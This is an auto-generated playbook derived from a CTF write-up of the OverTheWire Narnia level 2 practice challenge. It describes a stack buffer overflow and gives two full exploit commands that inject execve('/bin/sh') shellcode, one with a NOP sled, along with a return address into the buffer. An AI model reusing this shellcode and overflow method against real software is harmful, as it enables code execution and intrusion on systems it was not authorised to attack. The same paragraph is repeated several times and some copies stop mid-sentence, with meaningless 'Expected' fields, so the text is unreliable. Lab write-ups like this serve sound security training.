# Narnia 2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-ABC2424227AE081D`
> Repository: ChrisPritchard/ctf-writeups
> Original path: over-the-wire/Narnia/_old/narnia02.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/over-the-wire/Narnia/_old/narnia02.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

The buffer size is 128. I am going to insert the shellcode from narnia1 I came up with, prefixed with NOP instructions and post fixed with a return address that attempts to force the program to jump back into the buffer when it returns from main. Running GDB with the following string: ABCDEFGHIJKLMNOPQRSTUVWXYZ67890123456789AAAABBBBCCCCDDDDEEEEFFFFGGGGHHHHIIIIJJJJKKKKLLLLMMMMNNNNOOOOPPPPQQQQRRRRSSSSTTTTUUUUVVVVWWWWXXXXYYYYZZZZ Causes ret to be overflown with XXXX. So we can set the ret address to whatever by replacing XXXX in our dev string with something else. Breakpointing after the strcpy shows the first address of the buffer (containing ABCD in reverse order) is 0xffffd5a8. Our shellcode

## Concept

The buffer size is 128. I am going to insert the shellcode from narnia1 I came up with, prefixed with NOP instructions and post fixed with a return address that attempts to force the program to jump back into the buffer when it returns from main. Running GDB with the following string: ABCDEFGHIJKLMNOPQRSTUVWXYZ67890123456789AAAABBBBCCCCDDDDEEEEFFFFGGGGHHHHIIIIJJJJKKKKLLLLMMMMNNNNOOOOPPPPQQQQRRRRSSSSTTTTUUUUVVVVWWWWXXXXYYYYZZZZ Causes ret to be overflown with XXXX. So we can set the ret address to whatever by replacing XXXX in our dev string with something else. Breakpointing after the strcpy shows the first address of the buffer (containing ABCD in reverse order) is 0xffffd5a8. Our shellcode

## Objective

Reproduce the documented solution for Narnia 2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Steps
- Steps (command 2)

## Tools

python, gdb

## Phases

### analysis: Steps

The buffer size is 128. I am going to insert the shellcode from narnia1 I came up with, prefixed with NOP instructions and post fixed with a return address that attempts to force the program to jump back into the buffer when it returns from main. Running GDB with the following string: ABCDEFGHIJKLMNOPQRSTUVWXYZ67890123456789AAAABBBBCCCCDDDDEEEEFFFFGGGGHHHHIIIIJJJJKKKKLLLLMMMMNNNNOOOOPPPPQQQQRRRRSSSSTTTTUUUUVVVVWWWWXXXXYYYYZZZZ Causes ret to be overflown with XXXX. So we can set the ret address t

```bash
./narnia2 $(echo -e "\xeb\x0e\x31\xdb\x5b\x31\xc9\x31\xd2\x31\xc0\x83\xc0\x0b\xcd\x80\xe8\xed\xff\xff\xff\x2f\x62\x69\x6e\x2f\x73\x68AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\xa8\xd5\xff\xff")
```

**Expected:** return address that attempts to force the program to jump back into the buffer when it returns from main.

### analysis: Steps (command 2)

The buffer size is 128. I am going to insert the shellcode from narnia1 I came up with, prefixed with NOP instructions and post fixed with a return address that attempts to force the program to jump back into the buffer when it returns from main. Running GDB with the following string: ABCDEFGHIJKLMNOPQRSTUVWXYZ67890123456789AAAABBBBCCCCDDDDEEEEFFFFGGGGHHHHIIIIJJJJKKKKLLLLMMMMNNNNOOOOPPPPQQQQRRRRSSSSTTTTUUUUVVVVWWWWXXXXYYYYZZZZ Causes ret to be overflown with XXXX. So we can set the ret address t

```bash
./narnia2 $(echo -e "\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\xeb\x0e\x31\xdb\x5b\x31\xc9\x31\xd2\x31\xc0\x83\xc0\x0b\xcd\x80\xe8\xed\xff\xff\xff\x2f\x62\x69\x6e\x2f\x73\x68\xc0\xd5\xff\xff")
```

**Expected:** return address that attempts to force the program to jump back into the buffer when it returns from main.

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `over-the-wire/Narnia/_old/narnia02.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/over-the-wire/Narnia/_old/narnia02.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
